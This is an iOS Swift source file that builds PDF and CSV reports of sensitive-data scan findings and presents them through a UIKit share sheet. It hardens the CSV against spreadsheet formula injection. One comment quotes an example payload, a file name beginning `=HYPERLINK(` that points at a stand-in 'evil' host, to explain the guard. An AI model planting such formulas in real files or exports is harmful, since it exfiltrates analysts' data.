// Copyright Amazon.com, Inc. or its affiliates. All Rights Reserved.
// SPDX-License-Identifier: Apache-2.0

import UIKit
import SwiftUI

/// Which artifact(s) an "Export Report" produces. `both` preserves the original
/// iOS behavior (share a PDF and a CSV together) as an explicit choice, so the
/// chooser mirrors Android's PDF/CSV picker while keeping the old default reachable.
enum ReportFormat: String, CaseIterable, Identifiable {
    case pdf = "PDF Report"
    case csv = "CSV Data"
    case both = "PDF & CSV"
    var id: String { rawValue }
}

enum ReportGenerator {
    /// Build the share-sheet items for the chosen format. Callers set these as the
    /// `exportItems` that drive the share sheet; cleanup() deletes them afterward.
    static func items(format: ReportFormat, folderName: String,
                      documents: [FoundDocument], findingsByPath: [String: FileFindings]) -> [Any] {
        switch format {
        case .pdf:
            return [generatePDF(folderName: folderName, documents: documents, findingsByPath: findingsByPath)]
        case .csv:
            return [generateCSV(folderName: folderName, findingsByPath: findingsByPath)]
        case .both:
            return [generatePDF(folderName: folderName, documents: documents, findingsByPath: findingsByPath),
                    generateCSV(folderName: folderName, findingsByPath: findingsByPath)]
        }
    }

    // MARK: - CSV

    static func generateCSV(folderName: String, findingsByPath: [String: FileFindings]) -> URL {
        Telemetry.send(.reportExported, [.flag(.csv, true)])
        var lines = ["File,Finding Type,Confidence,Score,Line,Masked Value,Detector,Assessment"]
        for (_, file) in findingsByPath.sorted(by: { $0.value.name < $1.value.name }) {
            for f in file.findings {
                let assessment = f.verdictLabel.isEmpty ? "Uncertain" : f.verdictLabel
                // Every free-text cell goes through csvCell(), which neutralizes
                // spreadsheet formula injection (CWE-1236) — a scanned file name
                // reaches the report verbatim and could start with =/+/-/@.
                // numeric columns (score, line) are safe as-is.
                lines.append([
                    csvCell(file.name), csvCell(f.typeTitle), csvCell(f.confidence.label),
                    "\(f.confidenceScore)", "\(f.line)", csvCell(f.masked),
                    csvCell(f.validator), csvCell(assessment),
                ].joined(separator: ","))
            }
        }
        let content = lines.joined(separator: "\n")
        let dir = FileManager.default.temporaryDirectory
        let url = dir.appendingPathComponent("\(reportPrefix)\(sanitize(folderName)).csv")
        try? content.write(to: url, atomically: true, encoding: .utf8)
        // At-rest hardening parity with every other on-disk artifact (scratch
        // copies, Insights): complete file protection + backup-excluded. Reports
        // are masked-only and short-lived, but should match the same baseline.
        FileProtection.harden(directory: dir, file: url)
        return url
    }

    // MARK: - PDF

    static func generatePDF(folderName: String, documents: [FoundDocument],
                            findingsByPath: [String: FileFindings]) -> URL {
        Telemetry.send(.reportExported, [.flag(.pdf, true)])
        let pageRect = CGRect(x: 0, y: 0, width: 612, height: 792) // US Letter
        let margin: CGFloat = 50
        let contentWidth = pageRect.width - margin * 2
        let renderer = UIGraphicsPDFRenderer(bounds: pageRect)
        let data = renderer.pdfData { ctx in
            var y: CGFloat = 0

            func newPage() {
                ctx.beginPage()
                y = margin
            }

            func checkPageBreak(_ needed: CGFloat) {
                if y + needed > pageRect.height - margin { newPage() }
            }

            func drawText(_ text: String, font: UIFont, color: UIColor = .label) -> CGFloat {
                let para = NSMutableParagraphStyle()
                para.lineBreakMode = .byWordWrapping
                let attrs: [NSAttributedString.Key: Any] = [.font: font, .foregroundColor: color, .paragraphStyle: para]
                let size = CGSize(width: contentWidth, height: 9999)
                let boundingRect = (text as NSString).boundingRect(with: size, options: [.usesLineFragmentOrigin], attributes: attrs, context: nil)
                (text as NSString).draw(in: CGRect(x: margin, y: y, width: contentWidth, height: boundingRect.height), withAttributes: attrs)
                let h = boundingRect.height
                y += h
                return h
            }

            // Page 1: Header
            newPage()
            _ = drawText("Ferret Scan Report", font: .boldSystemFont(ofSize: 22))
            y += 8
            _ = drawText("Folder: \(folderName)", font: .systemFont(ofSize: 12), color: .secondaryLabel)
            _ = drawText("Date: \(Date().formatted(date: .abbreviated, time: .shortened))", font: .systemFont(ofSize: 12), color: .secondaryLabel)
            y += 16

            // Summary
            let totalFindings = findingsByPath.values.reduce(0) { $0 + $1.findingCount }
            let filesWithHits = findingsByPath.values.filter { $0.findingCount > 0 }.count
            let highCount = findingsByPath.values.reduce(0) { $0 + $1.high }
            _ = drawText("Summary", font: .boldSystemFont(ofSize: 16))
            y += 4
            _ = drawText("\(documents.count) files scanned · \(totalFindings) findings in \(filesWithHits) files · \(highCount) high-risk",
                         font: .systemFont(ofSize: 12))
            y += 20

            // Findings by file
            _ = drawText("Findings by File", font: .boldSystemFont(ofSize: 16))
            y += 8

            let filesWithFindings = findingsByPath.values
                .filter { $0.findingCount > 0 }
                .sorted { $0.name.localizedStandardCompare($1.name) == .orderedAscending }

            for file in filesWithFindings {
                checkPageBreak(60)
                _ = drawText(file.name, font: .boldSystemFont(ofSize: 11))
                y += 2
                for finding in file.findings {
                    checkPageBreak(20)
                    let line = "  \(finding.typeTitle)  ·  \(finding.confidence.label)  ·  Line \(finding.line)  ·  \(finding.masked)"
                    _ = drawText(line, font: .systemFont(ofSize: 10), color: .secondaryLabel)
                }
                y += 10
            }

            if filesWithFindings.isEmpty {
                _ = drawText("No sensitive data found.", font: .systemFont(ofSize: 12), color: .systemGreen)
            }
        }

        let dir = FileManager.default.temporaryDirectory
        let url = dir.appendingPathComponent("\(reportPrefix)\(sanitize(folderName)).pdf")
        try? data.write(to: url)
        FileProtection.harden(directory: dir, file: url)   // parity with CSV + other at-rest artifacts
        return url
    }

    /// Quote a CSV cell (RFC 4180: wrap in quotes, double embedded quotes) AND
    /// neutralize spreadsheet formula injection (CWE-1236). A cell beginning with
    /// a formula trigger (`= + - @`, tab, or CR) is evaluated as a formula by
    /// Excel/Sheets/LibreOffice even when quoted, so a scanned file literally
    /// named e.g. `=HYPERLINK("http://evil"&A2)` would run when the analyst opens
    /// the report. Prefixing with a single quote makes the spreadsheet treat the
    /// cell as literal text. Mirrors Android's ReportBuilder.q().
    ///
    /// Formula injection is all this handles. The OTHER way a cell lies to the
    /// analyst — bidi overrides and zero-width characters making a value render as
    /// something it is not — is neutralized upstream by `.displaySafe` at the
    /// decode boundary, so it is already gone by the time a value gets here. Do not
    /// re-add character filtering to this function; keep the two concerns separate.
    private static func csvCell(_ value: String) -> String {
        let triggers: Set<Character> = ["=", "+", "-", "@", "\t", "\r"]
        let guarded = (value.first.map { triggers.contains($0) } ?? false) ? "'" + value : value
        return "\"" + guarded.replacingOccurrences(of: "\"", with: "\"\"") + "\""
    }

    private static func sanitize(_ name: String) -> String {
        // Strip control characters + filesystem-unsafe chars (parity with Android
        // ReportBuilder.fileStem hardening). The character-level pass is
        // `String.displaySafe` (Shared/DisplaySafeText.swift) — this method used to
        // carry its own copy of that filter, and it was the only place in the app
        // that had one, which is how the bidi gap survived everywhere else.
        let cleaned = name
            .displaySafe
            .replacingOccurrences(of: "/", with: "-")
            .replacingOccurrences(of: "\\", with: "-")
            .replacingOccurrences(of: " ", with: "-")
            .trimmingCharacters(in: CharacterSet(charactersIn: ".-"))
        let truncated = String(cleaned.prefix(30))
        return truncated.isEmpty ? "scan" : truncated
    }

    /// Filename prefix shared by every generated report, so a crash-time sweep
    /// (ScanViewModel.purgeScratch) can find and delete leftovers.
    static let reportPrefix = "FerretScan-Report-"

    /// Delete generated report files once the share sheet is done with them.
    /// Reports contain masked-only data, but they still describe where sensitive
    /// data lives, so they must not linger in the temp dir after sharing. Pass
    /// the share-sheet items; non-URL entries are ignored. Safe to call after
    /// the share completes or is cancelled.
    static func cleanup(_ items: [Any]?) {
        for case let url as URL in items ?? [] where
            url.isFileURL && url.lastPathComponent.hasPrefix(reportPrefix) {
            try? FileManager.default.removeItem(at: url)
        }
    }
}

// NOTE: there is deliberately no `ShareSheet: UIViewControllerRepresentable` here.
// Wrapping UIActivityViewController for use inside a SwiftUI `.sheet` is the obvious
// approach and it is the bug: every screen that shared did so from a view that is
// itself presented as a sheet (Settings, Dashboard) or that already owns several
// `.sheet` modifiers (ContentView). The nested sheet competes for the same per-host
// presentation slot, so the share UI appeared for a frame and was torn down again.
// Use `.shareSheet(items:)` below, which presents on the UIKit side instead.

extension View {
    /// Presents a share sheet imperatively via UIKit, bypassing SwiftUI's single
    /// per-host presentation slot. Use this — NOT a nested `.sheet { ShareSheet }`
    /// — on any view that already owns a `.sheet` or `.fullScreenCover` that a
    /// sibling `.sheet` would collide with. PhotoScanView is the case: it is
    /// itself presented as a sheet AND hosts `.fullScreenCover`s (dashboard, photo
    /// viewer), so adding a `.sheet` there tears the whole view down when a cover
    /// presents. Presenting on the UIKit side sidesteps that entirely.
    ///
    /// Binds to an optional items array: set it to present; it is cleared (and the
    /// temp report files cleaned up) when the share finishes or is cancelled.
    func shareSheet(items: Binding<[Any]?>) -> some View {
        background(ActivityPresenter(items: items))
    }
}

/// Invisible UIKit host that presents a `UIActivityViewController` modally when
/// `items` becomes non-nil. Presenting from UIKit (rather than a SwiftUI `.sheet`)
/// keeps the share independent of the host view's own sheet/cover presentation.
private struct ActivityPresenter: UIViewControllerRepresentable {
    @Binding var items: [Any]?

    func makeCoordinator() -> Coordinator { Coordinator() }
    func makeUIViewController(context: Context) -> UIViewController { UIViewController() }

    func updateUIViewController(_ host: UIViewController, context: Context) {
        // Present only when we have items and aren't already presenting one.
        guard let items, !context.coordinator.isPresenting,
              host.presentedViewController == nil else { return }
        context.coordinator.isPresenting = true

        let activity = UIActivityViewController(activityItems: items, applicationActivities: nil)
        // iPad requires a popover anchor; harmless on iPhone (presents as a sheet).
        activity.popoverPresentationController?.sourceView = host.view
        activity.popoverPresentationController?.sourceRect =
            CGRect(x: host.view.bounds.midX, y: host.view.bounds.midY, width: 0, height: 0)
        activity.completionWithItemsHandler = { _, _, _, _ in
            context.coordinator.isPresenting = false
            ReportGenerator.cleanup(self.items)
            self.items = nil
        }
        // Defer so the host is settled in the window hierarchy before presenting.
        DispatchQueue.main.async { host.present(activity, animated: true) }
    }

    final class Coordinator { var isPresenting = false }
}

extension View {
    /// A shared "Export as…" chooser (PDF / CSV / Both) presented as a
    /// confirmationDialog. Every export surface (Scan overflow, Dashboard,
    /// Photo scan) uses this one modifier so the choice — and its parity with
    /// Android's PDF/CSV picker — stays identical everywhere. The `onPick`
    /// closure receives the chosen `ReportFormat`; build the share items with
    /// `ReportGenerator.items(format:…)`.
    func exportFormatChooser(isPresented: Binding<Bool>,
                             onPick: @escaping (ReportFormat) -> Void) -> some View {
        confirmationDialog("Export report as…", isPresented: isPresented, titleVisibility: .visible) {
            Button("PDF Report") { onPick(.pdf) }
            Button("CSV Data") { onPick(.csv) }
            Button("Both (PDF & CSV)") { onPick(.both) }
            Button("Cancel", role: .cancel) {}
        }
    }
}
